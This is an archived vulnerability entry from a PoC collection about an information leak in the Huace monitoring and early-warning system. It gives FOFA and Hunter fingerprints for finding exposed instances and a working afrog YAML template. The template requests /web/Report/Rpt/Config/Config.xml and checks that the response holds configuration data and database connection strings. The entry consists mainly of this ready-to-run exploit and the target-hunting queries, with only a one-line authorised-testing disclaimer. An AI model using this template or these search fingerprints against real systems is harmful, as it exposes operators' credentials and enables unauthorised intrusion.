---
title: 'huace-mews-config-xml-infoleak: 华测监测预警系统 config.xml 信息泄露'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 华测监测预警系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/huace-mews-config-xml-infoleak.yaml
biupoc_url: https://poc.biu.life/ti/p3XBST5fbMNAAFdG3IBUgxsOeCSnCIWsyGqtv9G6KxYCBr75svgYF_3eiIwc5sdUa9MyVyhjMwbIE0FXOFA9Uulqb1AZTU6NepC_cd5VYQWysf2YWZpwuT2Zd-B_zKY_GZRyj9A
references:
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://github.com/adysec/POC/blob/main/wpoc/%E5%8D%8E%E6%B5%8B%E7%9B%91%E6%B5%8B%E9%A2%84%E8%AD%A6%E7%B3%BB%E7%BB%9F/%E5%8D%8E%E6%B5%8B%E7%9B%91%E6%B5%8B%E9%A2%84%E8%AD%A6%E7%B3%BB%E7%BB%9FFileDownLoad.ashx%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/hackzkaq/article/details/133923362
- https://github.com/zan8in/wy876-POC
- https://cn-sec.com/archives/2136867.html
- https://deded.de/archives/6e9f3f95-634b-4e6a-8a0b-a40626765a66
- https://github.com/kk12-30/2025hvv
- https://cn-sec.com/archives/2108373.html
---

# huace-mews-config-xml-infoleak: 华测监测预警系统 config.xml 信息泄露

> 数据来源：[BiuPoC](https://poc.biu.life/ti/p3XBST5fbMNAAFdG3IBUgxsOeCSnCIWsyGqtv9G6KxYCBr75svgYF_3eiIwc5sdUa9MyVyhjMwbIE0FXOFA9Uulqb1AZTU6NepC_cd5VYQWysf2YWZpwuT2Zd-B_zKY_GZRyj9A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：华测监测预警系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

上海华测导航技术股份有限公司的华测监测预警系统可下载任意文件，如web.config文件等。fofa: icon_hash="-628229493"hunter: web.icon=="be8e2d43a4e9bc5ce43303ce55609199"

## PoC

```yaml
id: huace-mews-config-xml-infoleak

info:
  name: 华测监测预警系统 config.xml 信息泄露
  author: hufei
  severity: high
  verified: true
  description: |-
    上海华测导航技术股份有限公司的华测监测预警系统可下载任意文件，如web.config文件等。
    fofa: icon_hash="-628229493"
    hunter: web.icon=="be8e2d43a4e9bc5ce43303ce55609199"
  tags: huace,disclosure
  created: 2023/09/21

rules:
  r0:
    request:
      method: GET
      path: /web/Report/Rpt/Config/Config.xml
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'configuration') &&
      response.body.bcontains(b'appSettings') &&
      response.body.bcontains(b'connectionStrings')
expression: r0()
```

独立文件：[`pocs/2025/2025_huace-mews-config-xml-infoleak-华测监测预警系统-config-xml-信息泄露.yaml`](../../pocs/2025/2025_huace-mews-config-xml-infoleak-华测监测预警系统-config-xml-信息泄露.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/huace-mews-config-xml-infoleak.yaml
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://github.com/adysec/POC/blob/main/wpoc/%E5%8D%8E%E6%B5%8B%E7%9B%91%E6%B5%8B%E9%A2%84%E8%AD%A6%E7%B3%BB%E7%BB%9F/%E5%8D%8E%E6%B5%8B%E7%9B%91%E6%B5%8B%E9%A2%84%E8%AD%A6%E7%B3%BB%E7%BB%9FFileDownLoad.ashx%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/hackzkaq/article/details/133923362
- https://github.com/zan8in/wy876-POC
- https://cn-sec.com/archives/2136867.html
- https://deded.de/archives/6e9f3f95-634b-4e6a-8a0b-a40626765a66
- https://github.com/kk12-30/2025hvv
- https://cn-sec.com/archives/2108373.html
